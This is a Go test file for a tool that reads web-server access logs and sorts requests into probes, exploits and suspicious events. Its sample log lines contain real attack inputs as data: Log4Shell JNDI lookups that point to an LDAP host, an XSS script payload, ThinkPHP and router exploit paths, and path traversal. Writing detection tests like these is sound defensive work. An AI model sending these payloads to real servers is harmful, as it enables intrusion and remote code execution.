package sources

import (
	"context"
	"fmt"
	"io"
	"log/slog"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/moyaicloud/sneechbot/internal/config"
	"github.com/moyaicloud/sneechbot/internal/event"
)

const ts = `[05/Dec/2026:10:00:00 +0000]`

func TestParseAccessLine(t *testing.T) {
	cfg := config.Default().Sources.Webserver
	for _, tc := range []struct {
		name, line, kind, key string
	}{
		{"nginx probe refused", `198.51.100.7 - - ` + ts + ` "GET /.env HTTP/1.1" 404 153 "-" "Mozilla/5.0 (l9scan/2.0)"`, event.KindProbe, "/.env"},
		{"apache common probe", `198.51.100.7 - - ` + ts + ` "GET /.git/config HTTP/1.0" 403 199`, event.KindProbe, "/.git/config"},
		{"exploit, even if served", `198.51.100.8 - - ` + ts + ` "GET /?x=${jndi:ldap://198.51.100.1/a} HTTP/1.1" 200 612 "-" "curl/8.0"`, event.KindExploit, ""},
		{"attack tool", `198.51.100.9 - - ` + ts + ` "GET / HTTP/1.1" 200 612 "-" "sqlmap/1.7.2#stable"`, event.KindExploit, ""},
		{"IPv6 client", `2001:db8::7 - - ` + ts + ` "GET /phpmyadmin/ HTTP/1.1" 404 153 "-" "Mozilla/5.0"`, event.KindProbe, "/phpmyadmin"},
		{"password asked for", `198.51.100.7 - - ` + ts + ` "GET /phpmyadmin/ HTTP/1.1" 401 153 "-" "Mozilla/5.0"`, "", ""},
		{"router exploit refused", `198.51.100.7 - - ` + ts + ` "POST /boaform/admin/formLogin HTTP/1.1" 404 153 "-" "-"`, event.KindExploit, ""},
		{"such a page exists here", `198.51.100.7 - - ` + ts + ` "GET /goform/apply HTTP/1.1" 200 153 "-" "-"`, "", ""},
		{"search for attack words", `198.51.100.7 - - ` + ts + ` "GET /?s=union+select+/etc/passwd HTTP/1.1" 200 9000 "-" "Mozilla/5.0"`, "", ""},
		{"served sensitive path", `198.51.100.7 - - ` + ts + ` "GET /wp-login.php HTTP/1.1" 200 4096 "-" "Mozilla/5.0"`, "", ""},
		{"ordinary 404", `198.51.100.7 - - ` + ts + ` "GET /images/missing.png HTTP/1.1" 404 153 "https://example.com/" "Mozilla/5.0"`, "", ""},
		{"ordinary page", `198.51.100.7 - alice ` + ts + ` "GET /blog/ HTTP/2.0" 200 9000 "-" "Mozilla/5.0"`, "", ""},
		{"apache escaped quote", `198.51.100.7 - - ` + ts + ` "GET /search?q=\"x\" HTTP/1.1" 200 10 "-" "Mozilla/5.0"`, "", ""},
		{"nginx escaped quote", `198.51.100.7 - - ` + ts + ` "GET /?a=\x22><script>alert(1)</script> HTTP/1.1" 200 10 "-" "Mozilla/5.0"`,
			event.KindSuspicious, `/?a="><script>alert(1)</script>`},
		{"nginx escaped backslash", `198.51.100.7 - - ` + ts + ` "GET /?s=/Index/\x5Cthink\x5Capp/invokefunction&function=x HTTP/1.1" 404 10 "-" "x"`, event.KindExploit, ""},
		{"apache escaped backslash", `198.51.100.7 - - ` + ts + ` "GET /static/..\\..\\x HTTP/1.1" 404 10 "-" "x"`, event.KindExploit, ""},
		{"TLS junk on port 80", `198.51.100.7 - - ` + ts + ` "\x16\x03\x01\x02\x00\x01\x00\x01\xFC\x03\x03" 400 157 "-" "-"`, "", ""},
		{"empty request", `198.51.100.7 - - ` + ts + ` "-" 400 0 "-" "-"`, "", ""},
		{"not an access log", `Dec  5 10:00:00 web1 nginx[1]: worker process started`, "", ""},
	} {
		p, ok := ParseAccessLine(tc.line, &cfg)
		if (tc.kind != "") != ok || (ok && (p.Event.Kind != tc.kind || p.Event.Key != tc.key)) {
			t.Errorf("%s: ok=%v event=%+v, want kind %q key %q", tc.name, ok, p.Event, tc.kind, tc.key)
		}
		if ok && (p.Event.Source != event.SourceWeb || p.Event.Rule != event.RuleWeb || len(p.Event.Categories) == 0) {
			t.Errorf("%s: event = %+v", tc.name, p.Event)
		}
	}

	p, _ := ParseAccessLine(`198.51.100.7 - - `+ts+` "GET /.env HTTP/1.1" 404 153 "-" "Mozilla/5.0"`, &cfg)
	if p.Event.Detail != `GET /.env HTTP/1.1\nUser-Agent: Mozilla/5.0` || fmt.Sprint(p.Event.Categories) != "[19 21]" || p.Cloudflare {
		t.Errorf("probe event = %+v", p)
	}
	if p, ok := ParseAccessLine(`104.16.1.1 - - `+ts+` "GET /.env HTTP/1.1" 404 153 "-" "Mozilla/5.0"`, &cfg); !ok || !p.Cloudflare {
		t.Errorf("Cloudflare address not flagged: %+v", p)
	}
	for line, want := range map[string]string{
		`198.51.100.7 - - ` + ts + ` "GET / HTTP/1.1" 200 612 "-" "x"`:             "198.51.100.7",
		`2001:db8::7 - alice ` + ts + ` "-" 400 0`:                                 "2001:db8::7",
		`::ffff:198.51.100.7 - - ` + ts + ` "GET / HTTP/1.1" 200 612`:              "198.51.100.7",
		`crawler.example.com - - ` + ts + ` "GET / HTTP/1.1" 200 612`:              "", // Apache looked the name up
		`{"remote_addr":"198.51.100.7","request":"GET / HTTP/1.1","status":"200"}`: "",
	} {
		if ip, ok := AccessAddr(line); ok != (want != "") || ok && ip.String() != want {
			t.Errorf("%s: address %v, %v; want %q", line, ip, ok, want)
		}
	}
	cfg.IgnorePaths = []string{"/wp-login.php"}
	if _, ok := ParseAccessLine(`198.51.100.7 - - `+ts+` "GET /wp-login.php HTTP/1.1" 404 153 "-" "x"`, &cfg); ok {
		t.Error("ignore_paths not applied")
	}
}

func TestWebSourceFollowsGlobAndSkipsCloudflare(t *testing.T) {
	dir := t.TempDir()
	lines := map[string][]string{
		"site-a.access.log": {`198.51.100.7 - - ` + ts + ` "GET /.env HTTP/1.1" 404 153 "-" "x"`},
		"site-b.access.log": {
			`198.51.100.8 - - ` + ts + ` "GET /boaform/admin/formLogin HTTP/1.1" 404 153 "-" "x"`,
			`104.16.1.1 - - ` + ts + ` "GET /.env HTTP/1.1" 404 153 "-" "x"`,
		},
	}
	for name, ls := range lines {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(strings.Join(ls, "\n")+"\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	cfg := config.Default().Sources.Webserver
	cfg.Enabled, cfg.FromStart, cfg.Paths = true, true, []string{filepath.Join(dir, "*.access.log")}
	out := make(chan event.Event, 8)
	h := event.NewHealth()
	w := &Web{Cfg: &cfg, Out: out, Health: h, Offsets: &memOffsets{}, Now: time.Now,
		Logger: slog.New(slog.NewTextHandler(io.Discard, nil))}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{})
	go func() { _ = w.Run(ctx); close(done) }()
	defer func() { cancel(); <-done }()
	got := collect(out, 3, 3*time.Second)
	if len(got) != 2 {
		t.Fatalf("events = %+v", got)
	}
	time.Sleep(100 * time.Millisecond)
	for _, st := range h.Snapshot() {
		if st.Name == event.SourceWeb && (st.OK || !strings.Contains(st.Message, "Cloudflare")) {
			t.Fatalf("health should explain the Cloudflare addresses: %+v", st)
		}
	}
}

// Files that match a pattern are followed while they exist, also ones that
// appear later. What logrotate leaves behind isn't read again.
func TestWebFilesComeAndGo(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	attack := func(file, what string, at time.Time) {
		t.Helper()
		f, err := os.OpenFile(filepath.Join(dir, file), os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o600)
		if err != nil {
			t.Fatal(err)
		}
		defer f.Close()
		fmt.Fprintf(f, "45.135.232.10 - - [%s] \"GET /?%s=${jndi:ldap://x/a} HTTP/1.1\" 404 1 \"-\" \"-\"\n",
			at.Format("02/Jan/2006:15:04:05 -0700"), what)
	}
	now := time.Now()
	attack("a.log", "before-start", now)
	attack("a.log.1", "rotated-long-ago", now)
	attack("a.log.2.gz", "compressed", now)

	cfg := config.Default().Sources.Webserver
	cfg.Paths = []string{filepath.Join(dir, "*")}
	out, h := make(chan event.Event, 64), event.NewHealth()
	runSource(t, (&Web{Cfg: &cfg, Out: out, Health: h, Offsets: &memOffsets{}, Logger: quiet(), Now: time.Now,
		rescan: 40 * time.Millisecond, poll: 10 * time.Millisecond}).Run)
	expect := func(health string, want ...string) {
		t.Helper()
		var got []string
		for _, ev := range collect(out, len(want)+1, 400*time.Millisecond) {
			got = append(got, ev.Detail)
		}
		if len(got) != len(want) {
			t.Fatalf("got %q, want %q", got, want)
		}
		for i := range want {
			if !strings.Contains(got[i], "/?"+want[i]+"=") {
				t.Fatalf("got %q, want %q", got, want)
			}
		}
		if s := h.Snapshot(); len(s) != 1 || !strings.HasPrefix(s[0].Message, health) {
			t.Fatalf("health = %+v, want %q", s, health)
		}
	}
	expect("following 1 access log(s)")

	attack("b.log", "new-site", time.Now())
	expect("following 2 access log(s)", "new-site")

	attack("moved.log", "yesterday", now.Add(-24*time.Hour))
	attack("moved.log", "just-now", time.Now())
	expect("following 3 access log(s)", "just-now")

	attack("a.log", "last-line", time.Now())
	if err := os.Rename(filepath.Join(dir, "a.log"), filepath.Join(dir, "a.log.1")); err != nil {
		t.Fatal(err)
	}
	time.Sleep(60 * time.Millisecond) // looks for new files in between
	attack("a.log", "after-rotation", time.Now())
	expect("following 3 access log(s)", "last-line", "after-rotation")

	for _, f := range []string{"a.log", "a.log.1", "b.log", "moved.log"} {
		if err := os.Remove(filepath.Join(dir, f)); err != nil {
			t.Fatal(err)
		}
	}
	expect("no access log matches")
	attack("b.log", "back-again", time.Now())
	expect("following 1 access log(s)", "back-again")
}
